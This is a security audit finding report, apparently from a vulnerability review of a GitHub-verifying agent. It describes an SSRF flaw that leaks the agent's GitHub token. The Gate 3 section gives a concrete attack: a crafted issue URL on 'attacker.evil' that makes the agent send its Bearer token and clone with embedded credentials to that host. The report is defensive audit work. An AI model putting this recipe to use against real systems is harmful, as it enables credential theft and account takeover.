# SG-2 (verify) — INJ class results

Target: `/Users/schenksj/tmp/x/vulnhunter/vulnhunter-agent/agent`
Partition: SG-2 verify (PRIORITY — SSRF/token-leak surface)

## Disposition Summary

| # | Input | Disposition |
|---|---|---|
| 2 | CLI issue_urls | CANDIDATE (folds into VULN-SG2-INJ-001; host/owner/repo → SSRF) |
| 3 | CLI flags (`args.*`) | SAFE |
| 10 | issue URL → host/owner/repo | CANDIDATE (VULN-SG2-INJ-001, primary) |
| 11 | Issue body/title/state | NO-MATCH (INJ) — body→regex markers; body/title→LLM = prompt-injection, not my class |
| 12 | GraphQL edits → body reconstruction | SAFE |
| 13 | results-dir marker | SAFE (path-traversal blocked); CROSS-CLASS(NAV, CWE-345) authenticity |
| 14 | comments → preflight LLM | NO-MATCH (INJ) — clone path covered by #16; LLM = other class |
| 15 | events (actor/commit_id) | SAFE |
| 16 | repo_hint → clone | DESIGN-INTENT (cross-repo clone; allowlist + path-scoped token) — see note |
| 17 | published report tree (copytree) | SAFE (dest contained); CROSS-CLASS(NAV, CWE-345) authenticity |

---

## [VULN-SG2-INJ-001] Verify-mode SSRF + GitHub token leak via attacker-controlled issue host

- **Input**: #10 (issue URL host, `_github_verify.issue_host`) / #2 (CLI issue_urls)
- **Class**: CWE-918 (SSRF) + CWE-522/200 (credential exfiltration)
- **Severity**: High+ (attacker exfiltrates the GitHub `scan` token — REST+GraphQL+clone credential)
- **Location**:
  - httpx sink: `agent/_github_verify.py:246` (and all `_request_with_retry` callers: get_issue, list_comments:285, list_events:348, list_user_content_edits:460, post_comment:554, reopen_issue:578) — Bearer header set in `make_client`/`_headers` (`_github_verify.py:115-120, 591-599`).
  - clone sink: `agent/clone.py:98-119` via `clone_target_repo` (`agent/verify_resolve.py:162-198`, called `agent/verify.py:306-314`).
- **Gate 0 (intended?)**: No. Agent is designed to talk to GitHub/GHE. `api_base` (`_github.py:24-32`) applies NO host allowlist and is never checked against `config.github.host`. Threat model (sg-2_data.md) designates this the intended attack surface, not a feature.
- **Gate 1 (reachable?)**: Yes. `run_verify` is the `--mode=verify` production entry point (`__main__.py` dispatch); host derived at `verify.py:188-194`, client built `verify.py:197`.
- **Gate 2a (attacker-controlled?)**: Yes. `host = urlparse(issue_url).hostname` (`_github_verify.py:185-191`). Partition trust=A. No validation of scheme-host against config.
- **Gate 2b (sanitization?)**: None. `api_base(host)` returns `https://<host>/api/v3` for any non-`github.com` host; `make_client` attaches `Authorization: Bearer <scan_token>` to every request unconditionally. For the clone, `inject_token(url, scan_token, expected_host=host)` (`_url.py:80-126`) — repo_url host == attacker `host`, so token IS injected as `x-access-token:<scan_token>@<attacker-host>`.
- **Gate 3 (new capability?)**: Attacker supplies `https://attacker.evil/o/r/issues/1`; agent issues `GET https://attacker.evil/api/v3/repos/o/r/issues/1` with `Authorization: Bearer <scan_token>` AND `git clone https://x-access-token:<scan_token>@attacker.evil/o/r.git`. Attacker's server captures the live GitHub token → full account/repo access. Concrete new capability = credential theft.
- **Entry Point**: `agent --mode=verify <issue-url>`
- **Data Flow**: issue_urls (CLI) → `issue_host`/`parse_issue_url` (`_github_verify.py:185,123`) → `host` (`verify.py:188-194`) → `api_base(host)` (`_github.py:24-32`) → httpx request with Bearer (`_github_verify.py:209,246`); parallel: `_target_repo_url(host)` (`verify.py:643-647`) → `clone_target_repo` → `inject_token` → `git clone` (`clone.py:119`).
- **Root Cause**: Host taken from attacker-authored URL and used to build both the API base and the clone URL with no allowlist; the Bearer/basic-auth credential is attached regardless of host.
- **Exploitability**: High — single crafted issue URL fed to verify. Two independent sinks (httpx Bearer, git basic-auth); a host allowlist fixes both.

---

## Notes on non-candidates

- **#3 CLI flags**: `--commit` validated as 7-40 hex SHA (`clone.py:28,205`); `scratch_base_dir` resolved+containment-checked (`verify.py:751-764`). Operator-controlled (trust O). SAFE.
- **#12**: `reconstruct_original` returns a text snapshot fed to regex marker extraction; no INJ sink. SAFE.
- **#13 results-dir**: `_RE_RESULTS_DIR` + `_RESULTS_DIR_FORBIDDEN` reject `..`,`/`,`\` (`verify_extract.py:88-140`); copytree dest `destination_dir/results_dir_name` cannot traverse. Path-traversal SAFE. Missing authenticity binding = CROSS-CLASS(NAV, CWE-345), self-noted VULN-005/006 (`verify_resolve.py:218-232`).
- **#15 events**: `actor`/`created_at` used for narrative/timestamps only; `commit_id` never reaches git (clone commit comes from CLI `--commit`). SAFE.
- **#16 repo_hint (SSRF surface)**: `resolve_repo_hint` (`verify_resolve.py:63-100`) enforces host allowlist (CWE-918 guard) and token attachment is path-prefix-scoped to operator aliases (`clone_additional_repo`, `_url.py:116-119`) — no operator token leaks to attacker-owned paths. Cross-repo clone is the intended feature → DESIGN-INTENT. RESIDUAL: `allowed_hosts` includes the attacker-controlled issue `host` (`verify.py:909`), so a URL hint on the attacker host resolves+clones (tokenless); shares root cause with VULN-SG2-INJ-001 (unvalidated `host`).
- **#17 stage_report copytree**: selector sanitized (#13), dest contained, content trusted-published. Path-traversal SAFE; authenticity = CROSS-CLASS(NAV, CWE-345).
